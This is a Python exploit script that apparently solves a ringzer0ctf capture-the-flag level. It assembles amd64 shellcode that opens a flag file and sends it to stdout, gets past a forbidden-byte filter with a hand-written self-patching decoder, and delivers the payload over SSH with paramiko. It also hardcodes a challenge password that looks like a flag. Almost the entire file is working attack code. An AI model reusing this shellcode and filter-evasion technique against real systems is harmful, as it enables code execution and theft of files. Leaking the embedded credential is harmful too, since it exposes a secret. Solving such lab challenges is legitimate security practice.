#!/usr/bin/env python3
import os
import re
import subprocess
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10127
USER = "level5"
PASSWORD = os.environ.get("LEVEL5_PASSWORD", "FLAG-quGaa0q6ragf5h1zrcU1Kt4UDK")
FLAG_RE = re.compile(rb"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")
BAD = set(bytes.fromhex("0a0d2e2fff0f05")) | set(range(0x40, 0x66)) | {0x68}


def asm(source: str) -> bytes:
    return subprocess.check_output(
        [
            "python3",
            "-c",
            "from pwn import *; import sys; context.arch='amd64'; sys.stdout.buffer.write(asm(sys.stdin.read()))",
        ],
        input=source.encode(),
    )


def build_payload() -> bytes:
    # Stage reads the flag path from stdin, opens it, then sendfile()s it to stdout.
    # Forbidden bytes are submitted as predecessor placeholders and fixed in memory.
    stage2 = asm(
        """
        xor eax, eax
        mov edi, eax
        mov rsi, rsp
        mov dl, 32
        syscall
        mov rdi, rsp
        xor esi, esi
        cdq
        mov al, 2
        syscall
        mov esi, eax
        push 1
        pop rdi
        xor edx, edx
        mov r10d, 0x400
        mov al, 40
        syscall
        """
    )
    mutable = bytearray(stage2)
    # Offsets in the 38-byte stage:
    # 4/11 are REX.W bytes, 9-10/19-20/36-37 are syscall pairs,
    # 25 is pop rdi, and 28 is REX.B for r10d.
    for off in [4, 11, 25]:
        mutable[off] = 0x66
    for off in [9, 10, 19, 20, 36, 37]:
        mutable[off] -= 1
    mutable[28] = 0x3f
    patched_stage = bytes(mutable)

    decoder_tail = bytes.fromhex(
        # Patch the following 0x66 prefix into REX.W, then execute mov rcx, [rsp].
        "802d000000001e668b0c24"
        # +4: 0x66 -> 0x48
        "83c1048001e2"
        # +5: 0e 04 66 89 -> 0f 05 48 89
        "83e9fb81010101e200"
        # +8: 0e04 -> 0f05
        "83c1086681010101"
        # +6: 0x66 -> 0x5f
        "83c1068001f9"
        # +3: 0x3f -> 0x41
        "83c103800102"
        # +8: 0e04 -> 0f05
        "83c1086681010101"
        # ret to stage start, still on stack from the call
        "c3"
    )
    call = b"\xe8" + len(patched_stage).to_bytes(4, "little", signed=True)
    payload = call + patched_stage + decoder_tail
    hits = sorted(set(payload) & BAD)
    print(f"stage2_len={len(stage2)} decoder_len={len(decoder_tail)} total_len={len(payload)} bad_hits={[hex(x) for x in hits]}")
    if hits or len(payload) > 100:
        raise RuntimeError("payload violates filter")
    return payload


def run_shellcode(shellcode: bytes, post_send: bytes | None = b"/home/level5/level5.flag\x00\n") -> bytes:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        PORT,
        USER,
        PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=8,
        banner_timeout=8,
        auth_timeout=8,
    )
    chan = client.invoke_shell(width=120, height=40)
    chan.settimeout(0.0)
    buf = b""
    deadline = time.time() + 8
    while time.time() < deadline and b"shellcode>" not in buf:
        if chan.recv_ready():
            buf += chan.recv(4096)
        else:
            time.sleep(0.05)
    escaped = b"".join(f"\\x{x:02x}".encode() for x in shellcode)
    chan.send(escaped + b"\n" + (post_send or b""))
    out = b""
    deadline = time.time() + 8
    while time.time() < deadline:
        if chan.recv_ready():
            out += chan.recv(4096)
        else:
            time.sleep(0.05)
    client.close()
    return buf + out


def main():
    payload = build_payload()
    out = run_shellcode(payload)
    text = out.decode("latin-1", errors="replace")
    print(text)
    m = FLAG_RE.search(out)
    if not m:
        raise RuntimeError("no flag")
    print(f"LEVEL5_FLAG={m.group(0).decode()}")


if __name__ == "__main__":
    main()
